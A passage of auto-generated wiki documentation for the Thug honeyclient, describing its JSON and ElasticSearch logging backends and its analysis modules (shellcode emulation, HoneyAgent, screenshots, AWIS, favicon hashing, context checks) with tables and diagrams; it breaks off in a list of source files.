- Returns the ElasticSearch-assigned `_id` of the newly created document.

The entire `self.data` dict — containing all accumulated events for the session — is sent as a single document. Each analysis session produces exactly one document in the configured index.

**Export call flow diagram**

```mermaid
flowchart TD
    A["ThugLogging.log_event()"] --> B["resolve_method('export')"]
    B --> C["ElasticSearch.export(basedir)"]
    C --> D{"self.enabled?"}
    D -- "No" --> E["return None"]
    D -- "Yes" --> F["self.es.index(index, document=self.data)"]
    F --> G["return res['_id']"]
```

Sources: [thug/Logging/ThugLogging.py:233-241](), [thug/Logging/modules/ElasticSearch.py:83-88]()

---

## Module Registration

`ThugLogging.__init_config` reads `LoggingModules` and conditionally instantiates each:

```python
for name, module in LoggingModules.items():
    if self.check_module(name, config):
        self.modules[name.strip()] = module()
```

The key `"elasticsearch"` maps to the `ElasticSearch` class. The `check_module` call checks `log.ThugOpts.elasticsearch_logging` and `thug.conf` `enable`. If both pass, `ElasticSearch()` is instantiated and added to `self.modules`.

Sources: [thug/Logging/ThugLogging.py:120-130](), [thug/Logging/BaseLogging.py:34-38]()

---

## Relationship to Other Logging Backends

Unlike `MongoDB` (which stores each event type in a separate collection as it arrives), `ElasticSearch` batches everything into a single document at export time. Unlike flat JSON file logging, ElasticSearch does not require `file_logging` to be active — it writes directly to the remote cluster.

| Aspect | MongoDB | ElasticSearch | JSON file |
|---|---|---|---|
| Write timing | Per-event, incremental | Once at session end (`export`) | Once at session end (`export`) |
| Storage unit | Multiple collections, GridFS for binary | One document per session | One `.json` file per session |
| Binary content | GridFS (`fs.put(...)`) | Not stored | Base64 in document |
| Config section | `[mongodb]` | `[elasticsearch]` | `[json]` |
| Requires file_logging | No | No | Yes (for disk write) |

Sources: [thug/Logging/modules/ElasticSearch.py](), [thug/Logging/modules/MongoDB.py](), [thug/Logging/modules/JSON.py]()

---

## Failure Modes

| Condition | Result |
|---|---|
| `elasticsearch` Python package not installed | `ELASTICSEARCH_MODULE = False`; `ElasticSearch.__init__` returns early, `self.enabled = False` |
| `log.ThugOpts.elasticsearch_logging` is `False` | Module is never instantiated by `ThugLogging` |
| `thug.conf` `[elasticsearch] enable` is `false` | `check_module` returns `False`; module not instantiated |
| `thug.conf` file missing | `__init_config` returns `False`; `self.enabled = False` |
| ES server unreachable (`ping()` returns `False`) | Warning logged; `self.enabled = False`; `export` becomes a no-op |

Sources: [thug/Logging/modules/ElasticSearch.py:38-81](), [tests/Logging/modules/test_ElasticSearch.py:60-114]()

---

# Page: JSON Logging

# JSON Logging

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [tests/Analysis/test_Honeyagent.py](tests/Analysis/test_Honeyagent.py)
- [tests/DOM/test_HTTPSession.py](tests/DOM/test_HTTPSession.py)
- [tests/DOM/test_JSInspector.py](tests/DOM/test_JSInspector.py)
- [tests/DOM/test_Location.py](tests/DOM/test_Location.py)
- [tests/DOM/test_MimeTypes.py](tests/DOM/test_MimeTypes.py)
- [tests/DOM/test_Personality.py](tests/DOM/test_Personality.py)
- [tests/DOM/test_SchemeHandler.py](tests/DOM/test_SchemeHandler.py)
- [tests/Logging/modules/__init__.py](tests/Logging/modules/__init__.py)
- [tests/Logging/modules/test_ElasticSearch.py](tests/Logging/modules/test_ElasticSearch.py)
- [tests/Logging/modules/test_JSON.py](tests/Logging/modules/test_JSON.py)
- [tests/Logging/modules/test_MongoDB.py](tests/Logging/modules/test_MongoDB.py)
- [tests/Logging/test_BaseLogging.py](tests/Logging/test_BaseLogging.py)
- [tests/Logging/test_ThugLogging.py](tests/Logging/test_ThugLogging.py)
- [tests/ThugAPI/test_ThugOpts.py](tests/ThugAPI/test_ThugOpts.py)
- [tests/ThugAPI/test_Watchdog.py](tests/ThugAPI/test_Watchdog.py)
- [thug/DOM/Location.py](thug/DOM/Location.py)
- [thug/Logging/BaseLogging.py](thug/Logging/BaseLogging.py)
- [thug/Logging/Features.py](thug/Logging/Features.py)
- [thug/Logging/SampleLogging.py](thug/Logging/SampleLogging.py)
- [thug/Logging/ThugLogging.py](thug/Logging/ThugLogging.py)
- [thug/Logging/modules/ElasticSearch.py](thug/Logging/modules/ElasticSearch.py)
- [thug/Logging/modules/JSON.py](thug/Logging/modules/JSON.py)
- [thug/Logging/modules/Mapper.py](thug/Logging/modules/Mapper.py)
- [thug/Logging/modules/MongoDB.py](thug/Logging/modules/MongoDB.py)

</details>



This page documents the JSON logging module in Thug: what data it records, how the report is structured, when it writes files to disk, and how it interacts with the other logging backends (MongoDB and ElasticSearch). For a broader view of the entire logging subsystem and how it is orchestrated, see [7](). For MongoDB-specific storage of the JSON report, see [7.1](). For ElasticSearch logging, which builds directly on top of this module, see [7.2]().

---

## Role and Placement

The `JSON` class ([thug/Logging/modules/JSON.py:36-439]()) is one of several logging modules managed by `ThugLogging`. It collects all analysis data into a single in-memory Python dictionary during a session and serializes it to disk and/or other backends at the end of the session. Every other logging module that needs a full-session JSON export (notably `ElasticSearch`) inherits directly from `JSON`.

**Module activation diagram**

```mermaid
flowchart TD
    TL["ThugLogging.__init_config()"]
    TL --> BL["BaseLogging.check_module(name, config)"]
    BL --> OPT["log.ThugOpts.json_logging == True?"]
    BL --> CONF["thug.conf [json] enable = true?"]
    OPT -->|"yes + yes"| INST["JSON()  instantiated\nstored in ThugLogging.modules['json']"]
    OPT -->|"no"| SKIP["module skipped"]
    CONF -->|"no"| SKIP
```

Sources: [thug/Logging/ThugLogging.py:112-130](), [thug/Logging/BaseLogging.py:34-38]()

---

## Activation Flag: `json_enabled`

Every method in `JSON` is gated by the `json_enabled` property:

```python
@property
def json_enabled(self):
    return (
        log.ThugOpts.json_logging
        or "json" in log.ThugLogging.formats
        or self.provider
    )
```

| Condition | Effect |
|---|---|
| `log.ThugOpts.json_logging` is `True` | Module collects and writes data |
| `"json"` is in `log.ThugLogging.formats` | Enabled by a logging module that declares `"json"` as a format |
| `self.provider` is `True` | Always enabled — used by `ElasticSearch`, which calls `JSON.__init__(provider=True)` |

When `json_enabled` is `False`, every logging method returns immediately without modifying `self.data`.

Sources: [thug/Logging/modules/JSON.py:96-102](), [thug/Logging/modules/ElasticSearch.py:38-39]()

---

## Report Structure

The `self.data` dictionary is initialized in `JSON.__init__` and populated incrementally over the life of an analysis session.

**Top-level keys of `self.data`**

| Key | Type | Content |
|---|---|---|
| `url` | `str` | The root URL being analyzed |
| `timestamp` | `str` | Session start time (`datetime.datetime.now()`) |
| `logtype` | `str` | Always `"json-log"` |
| `thug` | `dict` | Thug version, JS engine, personality, plugin versions, and analysis options (see below) |
| `awis` | `list` | AWIS domain intelligence reports |
| `behavior` | `list` | Behavioral warning entries |
| `classifiers` | `list` | YARA classifier matches |
| `code` | `list` | Code snippets (JavaScript, VBScript, shellcode) |
| `connections` | `list` | URL-to-URL connections (iframe, redirect, link, etc.) |
| `cookies` | `list` | HTTP cookie attributes |
| `exploits` | `list` | Exploit events |
| `favicons` | `list` | Favicon dhash values |
| `files` | `list` | Downloaded binary samples (PE, PDF, JAR, etc.) |
| `images` | `list` | OCR results from images |
| `locations` | `list` | HTTP response metadata for each fetched URL |
| `screenshots` | `list` | Base64-encoded PDF screenshots |
| `features` | `dict` | Feature counters (added at export time if `features_logging` is enabled) |

**Contents of the `thug` sub-object**

```json
{
  "version": "<thug version>",
  "jsengine": {
    "engine": "<engine name>",
    "version": "<engine version>"
  },
  "personality": {
    "useragent": "<selected user-agent key>"
  },
  "plugins": {
    "acropdf": "<version or 'disabled'>",
    "javaplugin": "<version or 'disabled'>",
    "shockwaveflash": "<version or 'disabled'>"
  },
  "options": {
    "local": false,
    "nofetch": false,
    "proxy": null,
    "events": [],
    "delay": 0,
    "referer": "about:blank",
    "timeout": 600,
    "threshold": 0,
    "extensive": false
  }
}
```

Sources: [thug/Logging/modules/JSON.py:54-94]()

---

## Per-Event Data Schema

**`behavior` entries** — added by `add_behavior_warn` / `add_behavior`:

| Field | Description |
|---|---|
| `description` | Human-readable description of the event |
| `cve` | CVE identifier if applicable |
| `snippet` | Associated code snippet |
| `method` | Analysis method (default: `"Dynamic Analysis"`) |
| `timestamp` | Timestamp of the event |

**`connections` entries** — added by `log_connection`:

| Field | Description |
|---|---|
| `source` | Origin URL |
| `destination` | Destination URL |
| `method` | Navigation mechanism (`iframe`, `href`, `http-redirect`, etc.) |
| `flags` | Dict; `{"exploit": true}` if exploit-flagged |

**`locations` entries** — added by `log_location`:

| Field | Description |
|---|---|
| `url` | Fetched URL |
| `content` | Response body (string; `"NOT AVAILABLE"` if `code_logging` is off) |
| `status` | HTTP status code |
| `content-type` | Server-reported content type |
| `md5` | MD5 hash of content |
| `sha256` | SHA-256 hash of content |
| `ssdeep` | Ssdeep fuzzy hash |
| `flags` | Dict; `{"error": ...}` for fetch errors |
| `size` | Content size in bytes |
| `mimetype` | Computed MIME type |

**`exploits` entries** — added by `log_exploit_event`:

| Field | Description |
|---|---|
| `url` | URL where the exploit occurred |
| `module` | ActiveX control or plugin name |
| `description` | Exploit description |
| `cve` | CVE identifier |
| `data` | Additional exploit data |

**`code` entries** — added by `add_code_snippet` / `add_shellcode_snippet`:

| Field | Description |
|---|---|
| `snippet` | Code text (plain text or base64 for shellcode) |
| `language` | Language string (e.g., `"Javascript"`) |
| `relationship` | Relationship tag (e.g., `"Contained_Inside"`) |
| `tag` | UUID hex identifying the snippet |
| `method` | Analysis method |

**`classifiers` entries** — added by `log_classifier` (de-duplicated):

| Field | Description |
|---|---|
| `classifier` | Classifier name (`html`, `js`, `url`, etc.) |
| `url` | URL where the match occurred |
| `rule` | YARA rule name |
| `meta` | YARA rule metadata dict |
| `tags` | YARA rule tags |

Sources: [thug/Logging/modules/JSON.py:140-393]()

---

## Data Flow During a Session

**Call-site to JSON module data flow**

```mermaid
flowchart LR
    subgraph "ThugLogging (orchestrator)"
        TL_conn["log_connection()"]
        TL_loc["log_location()"]
        TL_exp["log_exploit_event()"]
        TL_cls["log_classifier()"]
        TL_code["add_code_snippet()"]
        TL_file["log_file()"]
        TL_event["log_event()"]
    end

    subgraph "JSON module  (self.data)"
        J_conn["data['connections']"]
        J_loc["data['locations']"]
        J_exp["data['exploits']"]
        J_cls["data['classifiers']"]
        J_code["data['code']"]
        J_file["data['files']"]
        J_export["export(basedir)"]
    end

    TL_conn --> J_conn
    TL_loc --> J_loc
    TL_exp --> J_exp
    TL_cls --> J_cls
    TL_code --> J_code
    TL_file --> J_file
    TL_event -->|"resolve_method('export')"| J_export
```

Sources: [thug/Logging/ThugLogging.py:233-238](), [thug/Logging/modules/JSON.py:174-408]()

---

## The `export` Method

`export(basedir)` is called by `ThugLogging.log_event` at the end of a session. It performs three actions in sequence:

1. **Feature injection** — If `features_logging` is enabled and `verbose` or `debug` mode is active, the feature counter dict from `log.ThugLogging.Features.features` is printed and then inserted as `self.data["features"]`.

2. **Serialization and disk write** — `json.dump` writes `self.data` into a `StringIO` buffer. If both `json_logging` and `file_logging` are enabled, the buffer is written to:
   ```
   <basedir>/analysis/json/analysis.json
   ```
   via `ThugLogging.store_content`.

3. **SVG graph generation** — A `Mapper` instance is constructed with the JSON log directory as `resdir`. Location and connection data from `self.data` are fed to `Mapper.add_data`, and `Mapper.write_svg` renders a graph to:
   ```
   <basedir>/analysis/graph.svg
   ```
   This step requires `pygraphviz` to be installed.

4. **Cache** — The `StringIO` is saved as `self.cached_data` for use by `get_json_data`.

Sources: [thug/Logging/modules/JSON.py:409-438](), [thug/Logging/modules/Mapper.py:94-320]()

---

## File Output Layout

When file logging is active (`log.ThugOpts.file_logging = True`), the JSON module writes:

```
<THUG_LOGBASE>/
  thug-logs/
    <url-md5>/
      <timestamp>/
        analysis/
          json/
            analysis.json       ← full session report
          graph.svg             ← URL connection graph (if pygraphviz is present)
```

`<THUG_LOGBASE>` defaults to the current working directory or a temp directory if the CWD is not writable. It can be overridden by the `THUG_LOGBASE` environment variable.

Sources: [thug/Logging/modules/JSON.py:423-431](), [thug/Logging/BaseLogging.py:40-68]()

---

## Storage in MongoDB

When MongoDB logging is enabled alongside JSON logging, `MongoDB.log_event` calls `MongoDB.log_json`, which retrieves the cached JSON string via `JSON.get_json_data(basedir)` and inserts it into the `json` collection as:

```json
{
  "analysis_id": "<ObjectId>",
  "report": "<full JSON string>"
}
```

This allows the full JSON report to be stored and queried alongside the other structured MongoDB collections.

**MongoDB JSON storage path**

```mermaid
flowchart TD
    LE["ThugLogging.log_event()"]
    LE -->|"resolve_method('export')"| JEXP["JSON.export(basedir)\ncaches to self.cached_data"]
    LE -->|"resolve_method('log_event')"| MLOGE["MongoDB.log_event(basedir)"]
    MLOGE --> MLOGJ["MongoDB.log_json(basedir)"]
    MLOGJ -->|"ThugOpts.json_logging == True"| GJM["log.ThugLogging.modules.get('json')"]
    GJM -->|"p.get_json_data(basedir)"| CACHE["JSON.cached_data.getvalue()"]
    CACHE --> INSERT["MongoDB.json.insert_one({analysis_id, report})"]
```

Sources: [thug/Logging/modules/MongoDB.py:406-427](), [thug/Logging/modules/JSON.py:435-439](), [thug/Logging/ThugLogging.py:233-238]()

---

## Relationship to ElasticSearch

`ElasticSearch` ([thug/Logging/modules/ElasticSearch.py:37-88]()) inherits all of `JSON` and overrides only `export`. By passing `provider=True` to `JSON.__init__`, it forces `json_enabled` to return `True` regardless of `log.ThugOpts.json_logging`, ensuring the in-memory `self.data` is always populated when ElasticSearch is active. Its `export` method indexes `self.data` directly into the configured ElasticSearch index instead of writing a file.

```mermaid
classDiagram
    class JSON {
        +data dict
        +cached_data StringIO
        +provider bool
        +json_enabled bool
        +set_url(url)
        +log_connection(src, dst, method, flags)
        +log_location(url, data, flags)
        +log_exploit_event(url, module, desc, cve, data)
        +log_classifier(classifier, url, rule, tags, meta)
        +add_code_snippet(snippet, lang, rel, tag, method)
        +add_shellcode_snippet(snippet, lang, rel, tag, method)
        +log_file(data, url, params)
        +log_cookies()
        +log_screenshot(url, screenshot)
        +log_favicon(url, dhash)
        +log_awis(report)
        +add_behavior_warn(desc, cve, snippet, method)
        +export(basedir)
        +get_json_data(basedir) str
    }
    class ElasticSearch {
        +enabled bool
        +export(basedir)
    }
    JSON <|-- ElasticSearch
```

Sources: [thug/Logging/modules/ElasticSearch.py:37-88](), [thug/Logging/modules/JSON.py:36-102]()

---

## The `Mapper` and SVG Graph

`Mapper` ([thug/Logging/modules/Mapper.py:75-368]()) is called from `JSON.export` to produce a visual graph of URL relationships. It reads `locations` and `connections` lists from `self.data` and constructs a directed graph using `pygraphviz`.

Node shapes are assigned by content type:

| MIME type prefix | Graph shape |
|---|---|
| `text/html`, `text/xml`, `text/css` | `box` |
| `image/` | `oval` |
| `application/javascript`, `text/javascript` | `hexagon` |
| Other | (no shape attribute) |

Nodes with an `"error"` flag in their `flags` dict are colored orange. Edges for `iframe` connections are also distinguished. The graph is written to `graph.svg` in the parent directory of the JSON log dir.

Sources: [thug/Logging/modules/Mapper.py:80-148](), [thug/Logging/modules/JSON.py:429-431]()

---

## `fix` — Encoding Normalization

Both `JSON` and `MongoDB` share a static `fix(data, drop_spaces=True)` method ([thug/Logging/modules/JSON.py:113-132]()). It:

1. Returns an empty string for falsy input.
2. Decodes `bytes` using charset detection (`log.Encoding.detect`), falling back to UTF-8.
3. Strips leading/trailing whitespace and removes embedded newlines when `drop_spaces=True`.

This ensures all string values stored in the JSON report are clean, consistently encoded strings.

---

## Configuration Summary

| Setting | Location | Effect on JSON logging |
|---|---|---|
| `ThugOpts.json_logging` | CLI flag / `ThugAPI.set_json_logging` | Enables the `JSON` module and activates all collection methods |
| `ThugOpts.file_logging` | CLI flag / `ThugAPI.set_file_logging` | Controls whether `analysis.json` is written to disk |
| `ThugOpts.code_logging` | CLI flag | Controls whether `content` fields in `locations` are populated; shellcode snippets always use base64 |
| `ThugOpts.features_logging` | CLI flag | Adds feature counters dict to `self.data["features"]` at export |
| `thug.conf` `[json] enable` | Configuration file | Must be `true` for the module to be instantiated |

Sources: [thug/Logging/BaseLogging.py:34-38](), [thug/Logging/modules/JSON.py:96-102](), [thug/Logging/modules/JSON.py:203-214](), [thug/Logging/modules/JSON.py:415-421]()

---

# Page: Analysis Modules

# Analysis Modules

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [.gitattributes](.gitattributes)
- [docs/Makefile](docs/Makefile)
- [docs/make.bat](docs/make.bat)
- [docs/source/_static/.gitignore](docs/source/_static/.gitignore)
- [docs/source/configuration.rst](docs/source/configuration.rst)
- [docs/source/docker.rst](docs/source/docker.rst)
- [docs/source/index.rst](docs/source/index.rst)
- [docs/source/intro.rst](docs/source/intro.rst)
- [docs/source/jshooks.rst](docs/source/jshooks.rst)
- [docs/source/logging.rst](docs/source/logging.rst)
- [docs/source/plugins.rst](docs/source/plugins.rst)
- [docs/source/usage.rst](docs/source/usage.rst)
- [tests/functional/test_brokenurl.py](tests/functional/test_brokenurl.py)
- [tests/functional/test_image_processing.py](tests/functional/test_image_processing.py)
- [tests/functional/test_mimehandler.py](tests/functional/test_mimehandler.py)
- [tests/functional/test_screenshot.py](tests/functional/test_screenshot.py)
- [tests/samples/misc/testInsertAdjacentHTML5.html](tests/samples/misc/testInsertAdjacentHTML5.html)
- [thug/Analysis/awis/AWIS.py](thug/Analysis/awis/AWIS.py)
- [thug/Analysis/awis/__init__.py](thug/Analysis/awis/__init__.py)
- [thug/Analysis/context/ContextAnalyzer.py](thug/Analysis/context/ContextAnalyzer.py)
- [thug/Analysis/context/__init__.py](thug/Analysis/context/__init__.py)
- [thug/Analysis/favicon/Favicon.py](thug/Analysis/favicon/Favicon.py)
- [thug/Analysis/favicon/__init__.py](thug/Analysis/favicon/__init__.py)
- [thug/Analysis/honeyagent/HoneyAgent.py](thug/Analysis/honeyagent/HoneyAgent.py)
- [thug/Analysis/screenshot/Screenshot.py](thug/Analysis/screenshot/Screenshot.py)
- [thug/Analysis/shellcode/Shellcode.py](thug/Analysis/shellcode/Shellcode.py)
- [thug/DOM/MIMEHandler.py](thug/DOM/MIMEHandler.py)
- [thug/DOM/W3C/HTML/Dataset.py](thug/DOM/W3C/HTML/Dataset.py)
- [thug/DOM/W3C/HTML/HTMLBodyElement.py](thug/DOM/W3C/HTML/HTMLBodyElement.py)
- [thug/DOM/W3C/HTML/HTMLElement.py](thug/DOM/W3C/HTML/HTMLElement.py)

</details>



This page gives an overview of the six specialized analysis modules that augment Thug's core analysis engine. These modules are invoked during or after DOM processing to perform deeper analysis on specific content types, page screenshots, domain intelligence, and environmental context. They are distinct from the core DOM traversal and HTTP machinery (see page [4](4)) and from the content classifiers (see page [6](6)).

The individual modules are documented in detail in their sub-pages:
- Shellcode emulation → [8.1](8.1)
- HoneyAgent Java sandbox → [8.2](8.2)
- Screenshot and image OCR → [8.3](8.3)
- AWIS, Favicon, and ContextAnalyzer → [8.4](8.4)

---

## Module Inventory

| Module | Class | File | Optional Dependency | Activation |
|---|---|---|---|---|
| Shellcode | `Shellcode` | `thug/Analysis/shellcode/Shellcode.py` | `pylibemu` and/or `speakeasy` | Auto, if either library is installed |
| HoneyAgent | `HoneyAgent` | `thug/Analysis/honeyagent/HoneyAgent.py` | `requests` + HoneyAgent server | `thug.conf` `[honeyagent] enable` |
| Screenshot | `Screenshot` | `thug/Analysis/screenshot/Screenshot.py` | `weasyprint` | `--screenshot` CLI flag / `enable_screenshot()` |
| AWIS | `AWIS` | `thug/Analysis/awis/AWIS.py` | `myawis` | `thug.conf` `[awis] enable` + `--awis` flag |
| Favicon | `Favicon` | `thug/Analysis/favicon/Favicon.py` | `dhash`, `Pillow` | Always active when favicon content is fetched |
| ContextAnalyzer | `ContextAnalyzer` | `thug/Analysis/context/ContextAnalyzer.py` | None | Always active; runs checks on every `Window` |

Sources: [thug/Analysis/shellcode/Shellcode.py:1-50](), [thug/Analysis/honeyagent/HoneyAgent.py:1-55](), [thug/Analysis/screenshot/Screenshot.py:1-51](), [thug/Analysis/awis/AWIS.py:1-60](), [thug/Analysis/favicon/Favicon.py:1-18](), [thug/Analysis/context/ContextAnalyzer.py:1-49]()

---

## Position in the Analysis Pipeline

The analysis modules sit downstream of the core DOM traversal engine (`DFT`) and are triggered by events that happen during content processing. `ThugLogging` orchestrates dispatch to the logging backends while specific modules like `Shellcode` and `HoneyAgent` are invoked directly at content-handling time.

**Diagram: Where analysis modules are invoked**

```mermaid
flowchart TD
    DFT["DFT\n(DOM traversal)"]
    WIN["Window\n(JS execution)"]
    MIME["MIMEHandler\n(content dispatch)"]
    TL["ThugLogging\n(orchestrator)"]

    DFT -->|"applet/JAR fetched"| HA["HoneyAgent.analyze()"]
    DFT -->|"page rendered"| SC["Screenshot.run()"]
    DFT -->|"window evaluated"| CTX["ContextAnalyzer.analyze()"]

    WIN -->|"shellcodes queue"| SH["Shellcode.check_shellcodes()"]

    MIME -->|"image/* content"| OCR["MIMEHandler.handle_image()\n→ perform_ocr_analysis()"]
    MIME -->|"favicon fetched"| FAV["Favicon.eval_dhash()"]

    TL -->|"log_awis()"| AWIS["AWIS.query()"]

    HA --> TL
    SC --> TL
    SH --> TL
    OCR --> TL
    FAV --> TL
    AWIS --> TL
    CTX --> TL
```

Sources: [thug/Analysis/shellcode/Shellcode.py:272-278](), [thug/Analysis/honeyagent/HoneyAgent.py:112-127](), [thug/Analysis/screenshot/Screenshot.py:21-50](), [thug/Analysis/context/ContextAnalyzer.py:46-48](), [thug/DOM/MIMEHandler.py:311-333](), [thug/Analysis/awis/AWIS.py:57-120]()

---

## Common Patterns

All six modules share a consistent design:

1. **Optional dependency guard** — each module wraps its `import` in a try/except and sets a boolean flag (e.g., `PYLIBEMU_MODULE`, `WEASYPRINT_MODULE`, `MYAWIS_MODULE`) to indicate availability at runtime.
2. **Configuration-gated activation** — modules that require external services read `thug.conf` via `configparser` during `__init__` and set `self.enabled = False` if the service is not configured or the feature flag is off.
3. **`ThugLogging` dispatch** — all findings are recorded by calling methods on `log.ThugLogging` (e.g., `log_screenshot`, `log_honeyagent`, `log_file`, `log_image_ocr`).

**Diagram: Class-level relationships between analysis modules and ThugLogging**

```mermaid
classDiagram
    class Shellcode {
        +enabled: bool
        +snippet
        +check_shellcodes()
        +check_shellcode(shellcode)
        +check_shellcode_pylibemu(shellcode, sc)
        +check_shellcode_speakeasy(shellcode, sc)
        +retrieve_URLDownloadToFile(url)
        +retrieve_WinExec(url)
    }

    class HoneyAgent {
        +enabled: bool
        +opts: dict
        +analyze(data, sample, basedir, params)
        +submit(data, sample, params)
        +save_report(response, basedir, sample)
        +save_dropped(response, basedir, sample)
        +dump_yara_analysis(result, sample)
    }

    class Screenshot {
        +enable: bool
        +content_types: tuple
        +run(window, url, response, ctype)
    }

    class AWIS {
        +enabled: bool
        +query(url)
        +awis_api: property
    }

    class Favicon {
        +eval_dhash(favicon)
    }

    class ContextAnalyzer {
        +checks: list
        +analyze(window)
        +context_analyzer_check_sharepoint_is_anonymous_user(window)
    }

    class ThugLogging {
        +log_screenshot(url, data)
        +log_honeyagent(log_dir, sample, report)
        +log_file(data, url, sampletype)
        +log_image_ocr(url, result)
        +shellcodes: set
        +shellcode_urls: set
    }

    Shellcode --> ThugLogging : "add_behavior_warn\nadd_shellcode_snippet"
    HoneyAgent --> ThugLogging : "log_honeyagent\nstore_content\nlog_file"
    Screenshot --> ThugLogging : "log_screenshot"
    AWIS --> ThugLogging : "log_awis (via caller)"
    Favicon --> ThugLogging : "log_favicon (via caller)"
    ContextAnalyzer --> ThugLogging : "log_classifier"
```

Sources: [thug/Analysis/shellcode/Shellcode.py:40-278](), [thug/Analysis/honeyagent/HoneyAgent.py:30-127](), [thug/Analysis/screenshot/Screenshot.py:15-51](), [thug/Analysis/awis/AWIS.py:19-120](), [thug/Analysis/favicon/Favicon.py:7-17](), [thug/Analysis/context/ContextAnalyzer.py:26-48]()

---

## Module Descriptions

### Shellcode

Class: `Shellcode` in [thug/Analysis/shellcode/Shellcode.py]()

Detects and emulates shellcode found in page content. At the end of each analysis window, `check_shellcodes()` drains a set (`log.ThugLogging.shellcodes`) of candidate strings accumulated during DOM traversal. Each candidate is converted to bytes via `build_shellcode()`, then submitted to one or both emulators in sequence: `pylibemu.Emulator` and `speakeasy.Speakeasy`. The emulation profile output is scanned for `URLDownloadToFile` and `WinExec` API calls, and any extracted URLs are immediately fetched via `Navigator`.

The `modules` tuple [thug/Analysis/shellcode/Shellcode.py:41-44]() drives the dispatch loop in `do_check_shellcode()` — each entry maps to a `check_shellcode_<name>` method.

### HoneyAgent

Class: `HoneyAgent` in [thug/Analysis/honeyagent/HoneyAgent.py]()

Submits Java JAR samples (applets) to an external HoneyAgent server via HTTP POST. The server URL is read from `thug.conf` under `[honeyagent] scanurl`. The `analyze()` method calls `submit()`, then `save_report()` and `save_dropped()` to persist the JSON report and any files the sandbox dropped. YARA rule matches embedded in the response are extracted by `dump_yara_analysis()` and logged as warnings.

Both `log.ThugOpts.honeyagent` and `self.enabled` must be `True` for analysis to proceed [thug/Analysis/honeyagent/HoneyAgent.py:112-116]().

### Screenshot

Class: `Screenshot` in [thug/Analysis/screenshot/Screenshot.py]()

Captures an HTML page as a PDF screenshot using `weasyprint`. The `run()` method is only active when `WEASYPRINT_MODULE` is `True` and `log.ThugOpts.screenshot` is set. The HTML is parsed with `bs4` (html5lib), `<img src>` attributes are normalized to absolute URLs via `log.HTTPSession.normalize_url`, and the result is written to a `BytesIO` buffer and dispatched to `log.ThugLogging.log_screenshot`. Only `text/html` responses are processed [thug/Analysis/screenshot/Screenshot.py:16]().

Image OCR (pytesseract) for image content types is handled separately by `MIMEHandler.handle_image()` and `perform_ocr_analysis()` in [thug/DOM/MIMEHandler.py:311-356]().

### AWIS

Class: `AWIS` in [thug/Analysis/awis/AWIS.py]()

Queries the Alexa Web Information Service for domain intelligence. Configuration requires `[awis] enable`, `apikey`, and `secretkey` in `thug.conf`. The `query()` method parses the hostname from the URL and calls `myawis.CallAwis.urlinfo()`. The fields extracted include `SiteRank`, `LinksInCount`, `SiteTitle`, `SiteDescription`, `OnlineSince`, and `AdultContent` [thug/Analysis/awis/AWIS.py:77-119]().

`log.ThugOpts.awis` is also checked at query time, allowing the CLI flag `--awis` to override without editing the config file.

### Favicon

Class: `Favicon` in [thug/Analysis/favicon/Favicon.py]()

Computes a perceptual difference hash (`dhash`) for favicon images using the `dhash` and `Pillow` libraries. The single static method `eval_dhash()` accepts raw bytes, opens them as a PIL `Image`, and returns the hex-formatted hash from `dhash.format_hex(row, col)`. The computed hash is logged by the caller via `log.ThugLogging.log_favicon`.

### ContextAnalyzer

Class: `ContextAnalyzer` in [thug/Analysis/context/ContextAnalyzer.py]()

Runs environment-specific introspection checks against a `Window` object after DOM processing. On initialization, `__init_checks()` uses `inspect.getmembers` to collect all methods whose names start with `context_analyzer_check` [thug/Analysis/context/ContextAnalyzer.py:33-35](). Each collected method is called with the current window by `analyze()`.

The only currently defined check, `context_analyzer_check_sharepoint_is_anonymous_user`, looks for the SharePoint `_spPageContextInfo` object and logs a classifier event if `isAnonymousGuestUser` is present. New checks can be added purely by naming convention without modifying `analyze()`.

---

## Enabling and Disabling Modules

| Module | How to enable | How to disable |
|---|---|---|
| Shellcode | Install `pylibemu` and/or `speakeasy` | Uninstall both libraries |
| HoneyAgent | Set `[honeyagent] enable = true` in `thug.conf` | Pass `-k` / `--no-honeyagent` at CLI |
| Screenshot | Call `thug.enable_screenshot()` or pass `--screenshot` | Call `thug.disable_screenshot()` |
| AWIS | Set `[awis] enable = true` in `thug.conf`, pass `--awis` | Omit `--awis` flag |
| Favicon | Always runs if `dhash`/`Pillow` installed | No explicit disable mechanism |
| ContextAnalyzer | Always runs | Remove or rename check methods |

Sources: [thug/Analysis/honeyagent/HoneyAgent.py:37-51](), [thug/Analysis/awis/AWIS.py:31-43](), [thug/Analysis/screenshot/Screenshot.py:18-22](), [thug/Analysis/shellcode/Shellcode.py:46-52]()

---

# Page: Shellcode Analysis

# Shellcode Analysis

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [tests/Encoding/test_Encoding.py](tests/Encoding/test_Encoding.py)
- [tests/functional/test_exploits.py](tests/functional/test_exploits.py)
- [tests/samples/exploits/mimikatz.js](tests/samples/exploits/mimikatz.js)
- [tests/samples/exploits/qakbot.html](tests/samples/exploits/qakbot.html)
- [thug/ActiveX/modules/System/Runtime/Serialization/Formatters/Binary/BinaryFormatter.py](thug/ActiveX/modules/System/Runtime/Serialization/Formatters/Binary/BinaryFormatter.py)
- [thug/ActiveX/modules/System/Security/Cryptography/FromBase64Transform.py](thug/ActiveX/modules/System/Security/Cryptography/FromBase64Transform.py)
- [thug/ActiveX/modules/System/Security/Cryptography/__init__.py](thug/ActiveX/modules/System/Security/Cryptography/__init__.py)
- [thug/ActiveX/modules/System/Security/__init__.py](thug/ActiveX/modules/System/Security/__init__.py)
- [thug/ActiveX/modules/System/Text/ASCIIEncoding.py](thug/ActiveX/modules/System/Text/ASCIIEncoding.py)
- [thug/ActiveX/modules/System/Text/__init__.py](thug/ActiveX/modules/System/Text/__init__.py)
- [thug/Analysis/awis/AWIS.py](thug/Analysis/awis/AWIS.py)
- [thug/Analysis/context/ContextAnalyzer.py](thug/Analysis/context/ContextAnalyzer.py)
- [thug/Analysis/context/__init__.py](thug/Analysis/context/__init__.py)
- [thug/Analysis/favicon/Favicon.py](thug/Analysis/favicon/Favicon.py)
- [thug/Analysis/favicon/__init__.py](thug/Analysis/favicon/__init__.py)
- [thug/Analysis/honeyagent/HoneyAgent.py](thug/Analysis/honeyagent/HoneyAgent.py)
- [thug/Analysis/screenshot/Screenshot.py](thug/Analysis/screenshot/Screenshot.py)
- [thug/Analysis/shellcode/Shellcode.py](thug/Analysis/shellcode/Shellcode.py)
